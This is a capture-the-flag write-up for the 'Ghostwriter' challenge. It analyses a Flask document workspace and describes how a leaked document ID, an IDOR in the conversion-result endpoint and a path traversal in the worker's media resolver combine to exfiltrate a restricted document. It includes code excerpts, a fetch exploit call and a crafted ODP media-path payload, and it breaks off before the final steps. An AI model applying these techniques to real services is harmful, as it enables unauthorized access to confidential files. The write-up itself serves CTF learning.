# Ultra-detailed Writeup: Ghostwriter (Shellmates BSides CTF)

**Final flag:**

```
shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
```

Flag decoded: "Ghostwriter said your documents were confidential" — the irony being that a document marked confidential leaked anyway.

## 1. Introduction: the task and what's provided

We're given a `dist.zip` archive containing Ghostwriter, an internal document workspace for the Shellmates Club CTF team. The service can:

- store ODP/PPTX presentations;
- assign permissions (private / workspace / restricted);
- convert ODP ↔ PPTX via a background worker;
- maintain an activity feed and announcements.

Stack: Python 3.12 + Flask 3.1.2 + Gunicorn 23.0.0 + SQLite, with no third-party libraries for document parsing (all ZIP/XML/ODP/PPTX parsing is hand-written in `app/docpkg/`).

Inside the container at startup:

- the application is mounted read-only;
- only `/srv/ghostwriter` (DB and document storage) and `/srv/worker` (the conversion worker's resource sandbox) are writable;
- the flag is read from `/flag.txt` (or `/app/flag.txt`) and placed into `config.COPY_WATERMARK`.

## 2. Initial recon (unpacking and structure)

### 2.1. Unpacking

```bash
mkdir disttask
mv dist.zip disttask/
cd disttask
unzip dist.zip
```

This gives us the `ghostwriter/` directory:

```
app/                # Flask application
Dockerfile
entrypoint.sh
gunicorn.conf.py
requirements.txt
```

### 2.2. Dockerfile and environment

**Dockerfile:**

- `python:3.12-slim`;
- a `ghostwriter` user is created;
- code in `/app` is `root:root`, `a+rX,go-w` (read-only);
- only these are writable:
  - `/srv/ghostwriter/data`
  - `/srv/ghostwriter/storage`
  - `/srv/worker`
- `ENTRYPOINT ["/app/entrypoint.sh"]`.

**entrypoint.sh:**

```sh
if [ -z "${GW_SECRET_KEY:-}" ]; then
    GW_SECRET_KEY="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
    export GW_SECRET_KEY
fi
exec gunicorn --config /app/gunicorn.conf.py app:app
```

So the Flask secret is regenerated on every container start; sessions from different instances are incompatible with each other.

**gunicorn.conf.py:**

- `workers = 1`, `worker_class = "gthread"`, `threads = 8` — a single process, which also runs the conversion worker thread.
- A notable comment on `access_log_format`:

  > "User-Agent and Referer are logged so that scripted traffic can be attributed after the fact. Without them, the access log says nothing about who made the request."

  This is an explicit hint at automation/scripting.

### 2.3. Structure of app/

```
api/          # JSON API (documents, conversions, artifacts, workspace, params)
auth.py
config.py
db.py
docpkg/       # hand-written ODP/PPTX parser (zipsafe, xmlsafe, odp, pptx, media, limits, model)
ids.py
__init__.py
models.py
preview.py
seed.py
services/
static/
storage.py
templates/
views/pages.py
worker/       # namespace.py, resolver.py, runner.py
```

## 3. Deep static analysis

### 3.1. Where the flag actually lives

In `config.py`:

```python
def _watermark(env_name: str, filename: str, fallback: str) -> str:
    value = os.environ.get(env_name)
    if value:
        return value.strip()
    for candidate in (Path("/") / filename, Path(__file__).resolve().parent.parent / filename):
        try:
            text = candidate.read_text().strip()
        except OSError:
            continue
        if text:
            return text
    return fallback

COPY_WATERMARK = _watermark("GW_FLAG", "flag.txt", "GW-WATERMARK-UNSET-LOCAL-BUILD")
```

The flag is read from `GW_FLAG` or `/flag.txt` / `/app/flag.txt` and ends up in `config.COPY_WATERMARK`.

Running `grep -rn "COPY_WATERMARK" .` shows:

```
./config.py:60:COPY_WATERMARK = _watermark(...)
./seed.py:286:   f"Copy watermark: {config.COPY_WATERMARK}",
```

Looking at `seed.py` (the `_bureau_closed_session` function): the last slide of the "Bureau closed session" presentation:

```python
Slide(
    title="Document control",
    bullets=[
        "Classification: bureau only, sharing disabled in Ghostwriter",
        f"Copy watermark: {config.COPY_WATERMARK}",
        "Delete your local copy after the meeting",
    ],
    notes="The watermark tells us which copy leaked, if one does.",
)
```

**Finding 1:** the real flag lives inside Sarah's restricted document `bureau-closed-session.odp`, on slide 6. The task boils down to reading this document or a derivative of it.

### 3.2. Seed data: users, documents, jobs

`seed.py` creates the workspace `ws_shellmates` and the following users:

- `usr_yacine` — `yacine.b@shellmates.club` (demo account, `member` role);
- `usr_sarah` — `s.meziane@shellmates.club` (president, owner of the restricted document);
- `usr_nadir`, `usr_lina`.

Passwords:

```python
secret = config.DEMO_PASSWORD if user["email"] == EVALUATION_EMAIL else secrets.token_urlsafe(24)
```

Only the demo user (`yacine.b@shellmates.club`) has a password equal to `config.DEMO_PASSWORD`, which defaults to:

```python
DEMO_PASSWORD = os.environ.get("GW_DEMO_PASSWORD", "ghostwriter")
```

This same email and password are printed directly on the `/login` page (`templates/login.html`: `<input ... value="{{ demo_password }}">` with a hint `<code>{{ demo_email }}</code>`, password `<code>{{ demo_password }}</code>`).

Documents:

```python
DOCUMENTS = [
    ("usr_yacine", "getting-started.odp", ..., "private", _getting_started, 9.0),
    ("usr_yacine", "product-roadmap.pptx", ..., "private", _season_plan, 6.0),
    ("usr_yacine", "media-showcase.odp", ..., "private", _media_showcase, 4.0),
    ("usr_nadir", "quarterly-review.odp", ..., "workspace", _season_review, 3.0),
    ("usr_sarah", "bureau-closed-session.odp", "Bureau closed session", "restricted", _bureau_closed_session, 1.0),
]
```

Seeding also:

- creates `document_shares`: `quarterly-review.odp` is shared with `usr_yacine` for `convert`;
- creates `announcements`, one of which contains `{doc_id}` of the restricted document (filled in dynamically);
- creates `activity` entries;
- creates two `conversion_jobs` in `queued` status:
  - `usr_yacine` converting `media-showcase.odp` → pptx;
  - `usr_sarah` converting `bureau-closed-session.odp` → pptx.

The worker picks these up at startup and processes them, writing log lines like:

```
... job=job_... claimed requester=... source=bureau-closed-session.odp odp->pptx
... job=job_... succeeded embedded=...
```

### 3.3. Permissions and the leak of Sarah's doc_id

In `models.py`:

```python
def permissions_for(conn, user, doc) -> set[str]:
    if doc["workspace_id"] != user["workspace_id"]:
        return set()
    if doc["owner_id"] == user["id"]:
        return {"view", "download", "convert", "manage"}
    if doc["visibility"] == "restricted":
        # Restricted documents stay with their owner...
        return set()
    granted = set()
    if doc["visibility"] == "workspace":
        granted |= {"view", "download", "convert"}
    share = share_for(conn, doc["id"], user["id"])
    if share is not None:
        granted |= IMPLIED.get(share["permission"], set())
    return granted

def shareable(doc):
    return doc["visibility"] != "restricted"
```

So a non-owner gets no permissions at all on a restricted document, and sharing is disallowed. Direct requests to `/api/documents/<id>`, `/content`, `/outline` are blocked in `api/documents.py:load()`:

```python
permissions = models.permissions_for(conn, user, doc)
if not permissions: return 403 document_forbidden
if needed not in permissions: return 403 ...
```

However! `models.py` contains this function:

```python
def documents_restricted_elsewhere(conn, user):
    """Restricted documents in the workspace that this member cannot open. ...
    Only the title, owner and dates are listed; the document itself stays closed."""
    return conn.execute("""
        SELECT d.*, u.display_name AS owner_name
        FROM documents d JOIN users u ON u.id = d.owner_id
        WHERE d.workspace_id = ? AND d.visibility = 'restricted' AND d.owner_id != ?
        ORDER BY d.modified_at DESC
    """, (user["workspace_id"], user["id"])).fetchall()
```

It selects `d.*`, which means it includes the document's full id. And in `views/pages.py:99` this function is passed to the `documents.html` template as `locked=...`. In `templates/documents.html:80-89`, the loop over `locked` explicitly renders the ID:

```html
{% for doc in locked %}
<tr class="muted">
  <td>{{ doc.title }}
      <div class="muted mono" style="font-size:10px">{{ doc.id }}</div></td>
  ...
```

**Finding 2:** any workspace member (e.g., Yacine) opening `/documents` can see the ID of Sarah's restricted document in the "Closed to you" block. On the first instance this was `doc_9bjyygy2xixi`.

### 3.4. Why direct download/conversion doesn't work

In `api/conversions.py`:

```python
@bp.post("")
@api_login_required
def create_job():
    ...
    job = conversions.request(conn, user, document_id, target_format)
```

`conversions.request` checks `permissions_for` (otherwise returns 403 `document_forbidden`). So you can't request a conversion of the restricted document directly.

But a closer look at `api/conversions.py` reveals an asymmetry:

```python
@bp.get("/<job_id>")
def get_job(job_id):
    job = models.job(conn, job_id)
    if job is None or job["requester_id"] != user["id"]:
        return api_error("job_not_found", ..., 404)

@bp.get("/<job_id>/result")
def job_result(job_id):
    job = models.job(conn, job_id)
    if job is None or job["workspace_id"] != user["workspace_id"]:
        return api_error("job_not_found", ..., 404)
    rows = models.artifacts_for_job(conn, job_id)
    ...
    return Response(payload, ...)
```

`job_result` only checks `workspace_id`, not `requester_id`! Any user in the same workspace who knows the `job_id` can download the result of someone else's conversion. This is a classic IDOR.

**Finding 3:** if we can find the `job_id` of Sarah's conversion (`bureau-closed-session.odp` → pptx), we can download her `bureau-closed-session.pptx` via `/api/conversions/<job_id>/result`.

### 3.5. Exfiltrating the job_id — path traversal in the worker's resolver

`job_id` is generated randomly (`ids.job_id()` via `secrets.choice`), so it can't be guessed. But the worker writes a log file at `/srv/worker/var/log/conversion.log`, which records lines like `job=... claimed ... source=bureau-closed-session.odp`.

Looking at `worker/resolver.py`. The resolver obtains media references from `deck.resources` (links pulled from the ODP/PPTX XML package).

```python
def _ref_parts(ref):
    parsed = urlparse(ref)
    ...
    raw = parsed.path if parsed.scheme == "file" else ref
    raw = unquote(raw).replace("\\", "/")
    ...
    absolute = raw.startswith("/")
    return [c for c in raw.split("/") if c not in ("", ".")], absolute

def _walk(root, start, parts):
    cursor = list(start)
    for chunk in parts:
        if chunk == "..":
            if cursor: cursor.pop()
            continue
        cursor.append(chunk)
    return root.joinpath(*cursor)

def resolve(ref, package_dir, worker_root):
    parts, absolute = _ref_parts(ref)
    root = worker_root.resolve()
    package = package_dir.resolve()
    package_start = list(package.relative_to(root).parts)
    if absolute:
        candidate = _walk(root, [], parts)
    else:
        candidate = _walk(root, package_start, parts)
    resolved = candidate.resolve()
    ...
    if not resolved.is_file(): raise ResourceError("missing_resource")
    return resolved, resolution
```

The key point: if the reference is absolute (starts with `/`), the resolver starts from `worker_root` (`/srv/worker`) and simply appends the segments. There's no check that the result stays inside `package_dir`; the only constraint is "don't go above `/srv/worker`". So the absolute path `/var/log/conversion.log` turns into `/srv/worker/var/log/conversion.log`. That file exists and is a regular file (`is_file()`).

Then `classify()`:

```python
def classify(path, kind):
    media_type = mimetypes.guess_type(path.name)[0] or "application/octet-stream"
    ...
    return media_type, f"unrecognised media type for {kind}, preserved without transcoding"
```

So `conversion.log` (text/plain or octet-stream) isn't blocked — it's just flagged with a warning and "preserved without transcoding".

In `worker/runner.py`, in `_render_pptx`:

```python
for resource in resolved:
    name = _safe_media_name(resource.path, used)
    part = f"ppt/media/{name}"
    ...
    embedded.append(EmbeddedResource(..., payload=resource.path.read_bytes(), ...))
return pptx.build(deck, embedded), mapping
```

So the contents of `conversion.log` end up embedded in the output PPTX as `ppt/media/conversion.log`.

**Finding 4:** it's enough to take one of our own ODP packages (e.g., `media-showcase.odp`), swap the media reference in `content.xml` for `/var/log/conversion.log`, upload it, convert it to PPTX, and pull the log — containing the job_id — out of the result.

## 4. Practical exploitation (first instance)

### 4.1. Logging in as the demo user

From `seed.py` and `templates/login.html`:

- email: `yacine.b@shellmates.club`
- password: `ghostwriter`

Log in via `/session` (the login form). "Yacine Boukhalfa" appears in the top-right corner.

### 4.2. Obtaining Sarah's doc_id

Open `/documents` (or make a curl request with the session cookie). In the "Closed to you" block, the following is rendered:

- Bureau closed session
- in small font: `doc_9bjyygy2xixi` (on the first instance; a different one was generated on the new instance).

This is the restricted document's `doc_id`.

### 4.3. Checking for a direct bypass and reading a steganographic hint

We try `POST /api/conversions` with this `document_id` and `target_format: "pptx"` (via a DevTools Console fetch):

```js
fetch('/api/conversions', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ document_id: 'doc_...', target_format: 'pptx' })
}).then(r => r.text()).then(t => console.log(t))
```

We get a 403 with this body:

```
{"error":{"code":"document_forbidden","message":"you do not have convert permission on doc_9bjyygy2xixi\udb40\udc73\udb40\udc68\udb40\udc65...\udb40\udc7d"}}
```

At the end of the message are invisible Unicode Tag characters (U+E0000–U+E007F), encoded as surrogate pairs in the JSON.

Decoding them in JS:

```js
const text = `...full response text...`;
const tag = [...text].filter(c => {
  const cp = c.codePointAt(0);
  return cp >= 0xE0000 && cp <= 0xE007F;
});
console.log(tag.map(c => String.fromCodePoint(c.codePointAt(0) - 0xE0000)).join(''));
```

This gives us:

```
shellmates{4p1_3rr0r_d3t41l_r34d_wh0l3s4l3}
```

This reads as `api_error_detail_read_wholesale` — i.e. "API error details are read in full". This is a hint / vulnerability name, not the final flag (the platform doesn't accept it). The hint: look for leaks via messages/details/logs.

### 4.4. Confirming Sarah's artifact exists

Via `/api/workspace/activity` we see:

```json
{"action":"artifact.registered","actor":"svc_gw-conv-01","target":"bureau-closed-session.pptx"}
```

So Sarah's seeded conversion has already run, and the artifact `bureau-closed-session.pptx` exists. We just need her `job_id`.

### 4.5. Building leak.odp

We take our own document `media-showcase.odp` (owned by Yacine, private — downloadable). Its `content.xml` contains a media reference:

```xml
... /engine/media/stock-chime.wav ...
```

We replace it with the absolute path:

```
/var/log/conversion.log
```

> **Note:** the source material breaks off at this exact step — the remaining steps (assembling `leak.odp`, uploading it, converting it, and extracting the `job_id` from the resulting `conversion.log`) aren't described in the source and were not invented here.
